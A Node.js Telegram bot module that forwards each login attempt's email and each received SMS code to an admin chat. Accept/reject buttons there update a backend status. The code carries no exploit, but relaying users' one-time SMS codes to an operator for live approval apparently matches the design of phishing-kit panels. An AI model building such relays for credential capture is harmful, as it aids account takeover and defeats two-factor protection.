const TelegramBot = require("node-telegram-bot-api");
const fetch = require("node-fetch");

const BOT_TOKEN = process.env.BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;
const APP_URL = process.env.APP_URL;

// Start bot in polling mode
const bot = new TelegramBot(BOT_TOKEN, { polling: true });

/**
 * Sends approval request to Telegram with buttons.
 * type: "Login" or "SMS" to distinguish different flows.
 */
function sendApprovalRequest(codeOrEmail, type = "Login") {
  const messageText = type === "SMS"
    ? `Ndewech?!\nNew SMS code received: ${codeOrEmail}`
    : `Ndewech?!\nNew login attempt: ${codeOrEmail}`;

  const options = {
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Balla", callback_data: `accept|${codeOrEmail}` },
          { text: "❌ Nsa", callback_data: `reject|${codeOrEmail}` },
        ],
      ],
    },
  };

  bot.sendMessage(ADMIN_CHAT_ID, messageText, options);
}

// Handle button clicks
bot.on("callback_query", async (query) => {
  let [action, codeOrEmail] = query.data.split("|");
  codeOrEmail = codeOrEmail.trim();
  const status = action === "accept" ? "accepted" : "rejected";

  try {
    // Update status on backend
    await fetch(`${APP_URL}/update-status`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ code: codeOrEmail, status }),
    });

    await bot.answerCallbackQuery(query.id, {
      text: `✅ You ${status} ${codeOrEmail}`,
    });

    await bot.editMessageText(
      `🔐 ${codeOrEmail} has been *${status.toUpperCase()}*`,
      {
        chat_id: query.message.chat.id,
        message_id: query.message.message_id,
        parse_mode: "Markdown",
      }
    );
  } catch (err) {
    console.error("❌ Failed to update status:", err);
    bot.sendMessage(ADMIN_CHAT_ID, `⚠️ Error updating status for ${codeOrEmail}`);
  }
});

// Start command
bot.onText(/\/start/, (msg) => {
  bot.sendMessage(msg.chat.id, "✅ Bot is running and waiting for approvals.");
});

module.exports = { sendApprovalRequest };
